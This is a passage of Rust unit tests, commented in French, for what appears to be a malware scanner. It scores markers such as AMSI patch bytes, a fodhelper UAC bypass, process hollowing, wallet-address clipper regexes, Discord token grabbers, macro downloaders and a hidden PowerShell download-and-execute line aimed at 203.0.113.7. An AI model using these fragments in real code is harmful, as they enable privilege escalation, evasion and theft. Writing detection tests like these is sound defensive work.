        // Un programme natif qui se sert d'AMSI contient ces octets par hasard ; dans du .NET, c'est le contournement.
        let mut native = crate::hidden!("AmsiScanBuffer").into_bytes();
        native.extend_from_slice(b"\0\xb8\x57\x00\x07\x80\xc3");
        assert_eq!((weight(&content(&Hits::of(&native), PROGRAM)), weight(&content(&Hits::of(&native), Body::Program { dotnet: true }))), (0, 55));
        let patch = marks!["AmsiScanBuffer", "0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3"];
        assert_eq!((w(&patch, PROGRAM), w(&patch, Body::Program { dotnet: true }), rate(&read(&patch, PROGRAM), Trust::Windows)), (55, 55, 0));
        assert!(read(&patch, Body::Script)[0].trick);
        // Devenir administrateur sans rien demander.
        let bypass = marks![r"Software\Classes\ms-settings\shell\open\command", "fodhelper.exe"];
        assert!(read(&bypass, Body::Script).iter().any(|c| c.trick && c.weight == 55));
        assert_eq!((w(&bypass, PROGRAM), rate(&read(&bypass, PROGRAM), Trust::Windows)), (55, 0));
        assert_eq!(w(&marks!["fodhelper.exe"], PROGRAM), 0);
        // Vider un programme honnête pour s'y loger : grave dans du .NET ou un script, banal ailleurs.
        let hollow = marks!["NtUnmapViewOfSection", "VirtualAllocEx", "WriteProcessMemory", "SetThreadContext", "ResumeThread"];
        assert_eq!((w(&hollow, Body::Program { dotnet: true }), w(&hollow, Body::Script), w(&hollow, PROGRAM), w(&hollow[1..], Body::Script)), (55, 55, 0, 0));
        // Remplacer l'adresse copiée par la sienne.
        let clipper = marks!["AddClipboardFormatListener", "bc1[a-z0-9]{39,59}", "0x[a-fA-F0-9]{40}", "[13][a-km-zA-HJ-NP-Z1-9]{25,34}", "T[A-Za-z1-9]{33}", "ltc1[a-z0-9]{39,59}"];
        assert_eq!((w(&clipper, PROGRAM), w(&clipper[..4], PROGRAM), w(&clipper[1..], PROGRAM)), (70, 60, 15));
        // Code d'attaque standard, programme écrit en texte.
        assert_eq!(w(&marks!["byte[] buf = { 0xfc, 0x48, 0x83, 0xe4, 0xf0, 0xe8, 0xc0 };"], PROGRAM), 70);
        assert_eq!((w(&marks!["$a = 'TVqQAAMAAAAEAAAA//8AALg'"], Body::Script), w(&marks!["TVqQAAMAAAAEAAAA//8AALg"], PROGRAM)), (35, 20));
        // Adresse faite de chiffres : un indice pour un programme, rien pour un document.
        assert_eq!((w(&marks!["http://203.0.113.7/a"], PROGRAM), w(&marks!["http://203.0.113.7/a"], Body::Document)), (10, 0));
        // Programme Python emballé qui embarque de quoi lire et envoyer les mots de passe.
        let python = marks!["_MEIPASS", "win32crypt", "Crypto.Cipher.AES", "requests.adapters", "discord_webhook", "pynput", "PIL.ImageGrab"];
        assert_eq!((w(&python, PROGRAM), w(&python[..5], PROGRAM), w(&python[..4], PROGRAM), w(&python[1..], PROGRAM)), (75, 60, 15, 0));
        // Script transformé en programme, archive qui se déballe sans rien montrer.
        assert_eq!((w(&marks!["PS2EXE"], PROGRAM), w(&marks!["_MEIPASS"], PROGRAM)), (25, 0));
        assert_eq!(w(&marks![";!@Install@!UTF-8!", "GUIMode=\"2\""], PROGRAM), 30);
    }

    #[test]
    fn documents_and_pages_that_carry_code() {
        let program = marks!["MZ\u{90}\0\u{3}\0\0\0This program cannot be run in DOS mode."];
        assert_eq!((w(&program, Body::Document), w(&program, Body::Page), w(&program, Body::Script), w(&program, PROGRAM)), (45, 45, 45, 0));
        // Macros : jugées sur leur texte, pas sur le corps du document.
        let m = |parts: &[String]| weight(&macros(&Hits::of(parts.join("\n").as_bytes())));
        let text = marks!["Sub AutoOpen()", "Set s = Shell.Application", "URLDownloadToFile 0, a, b, 0, 0"];
        assert_eq!((m(&text), m(&text[..2]), m(&text[..1]), m(&text[1..])), (55, 35, 0, 0));
        assert_eq!(m(&marks!["WScript.Shell", "MSXML2.XMLHTTP", "ADODB.Stream"]), 25);
        // Les mêmes mots dans le corps d'un document, ou dans un programme : un texte qui en parle.
        assert_eq!((w(&text, Body::Document), w(&text, PROGRAM)), (0, 0));
        // Les classes d'une archive Java : seul le portrait d'un voleur de comptes compte.
        let grabber = marks![r"discord\Local Storage\leveldb", r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}", "https://discord.com/api/webhooks/1/abc"];
        let found = read(&grabber, Body::Classes);
        assert!(weight(&found) >= SUSPECT && found.len() == 1 && found[0].text.contains("Discord"), "{found:?}");
        assert_eq!(w(&marks!["https://discord.com/api/webhooks/1/abc", "launcher_profiles.json"], Body::Classes), 0);
        // Faille de l'éditeur d'équations, objet chargé tout seul.
        assert!(read(&marks!["{\\rtf1", "\\objdata", "Equation.3"], Body::Document).iter().any(|c| c.trick && c.weight == 55));
        assert_eq!(w(&marks!["\\objupdate", "\\objdata"], Body::Document), 40);
        // PDF.
        assert_eq!(w(&marks!["/Launch"], Body::Document), 35);
        let pdf = marks!["/OpenAction", "/JavaScript", "/EmbeddedFile"];
        assert_eq!((w(&pdf, Body::Document), w(&pdf[..2], Body::Document)), (30, 0));
        // Page web qui fabrique un programme et le fait télécharger.
        let page = marks!["msSaveOrOpenBlob", "createObjectURL", "new Blob(", "window.atob", "var d = 'TVqQAAMAAAAEAAAA//8AALg'"];
        let found = read(&page, Body::Page);
        assert!(weight(&found) >= SUSPECT && found.iter().any(|c| c.text.starts_with("Page web qui fabrique un programme")), "{found:?}");
        assert_eq!(w(&page[..3], Body::Page), 0);
    }

    #[test]
    fn words_scattered_in_a_big_program_are_not_a_trap() {
        let filler = "function add(a, b) { return a + b; }\n".repeat(150);
        // Un gros script de site web : de quoi télécharger ici, de quoi cacher une fenêtre là,
        // une adresse plus loin.
        let scattered = format!("x = new ActiveXObject('Msxml2.XMLHTTP');\n{filler}y.invoke(z);\n{filler}spawn(cmd, {{ windowsHide: true, createNoWindow: true }});\n{filler}open('http://203.0.113.7/a');\n");
        assert!(script(&scattered).is_empty(), "{:?}", script(&scattered));
        // Les mêmes traits réunis en une ligne, au milieu du même programme : le piège est vu.
        let trap = format!("{filler}powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a')\"\n{filler}");
        assert!(weight(&script(&trap)) >= 75, "{:?}", script(&trap));
        // Un mot court n'est pas reconnu à l'intérieur d'un mot plus long.
        assert!(script("if (confirm ('ok')) { libcurl (x); viex (y); downloadFile(u) }").is_empty());
        assert!(whole("a | iex", "iex") && whole("iex(x)", "iex") && !whole("viex", "iex") && !whole("iexplore", "iex") && whole("x; irm y", "irm ") && !whole("confirm y", "irm "));
        // Le PC lui-même et le réseau de la maison ne sont pas des adresses d'inconnus.
        assert!(bare_address("http://203.0.113.7/a") && !bare_address("http://127.0.0.1:8080/") && !bare_address("http://192.168.1.20/") && !bare_address("http://10.0.0.2/"));
        assert!(!bare_address("http://172.20.1.1/") && !bare_address("https://exemple.test/") && !bare_address("http://1.2.3/"));
        // Une commande codée est un long mot en base64, pas n'importe quel mot après « -e ».
        assert!(script("grep -e unTresLongMotQuiNestPasDuBase64(du_tout)").is_empty());
        // Cacher sa fenêtre pour exécuter du code déjà sur place pèse moins que pour télécharger.
        assert_eq!(weight(&script("Start-Process x -WindowStyle Hidden; Invoke-Command -ScriptBlock $b")), 20);
        assert_eq!(passages(&"mot ".repeat(1500)).len(), 5);
        assert_eq!(passages("court"), ["court"]);
    }
}
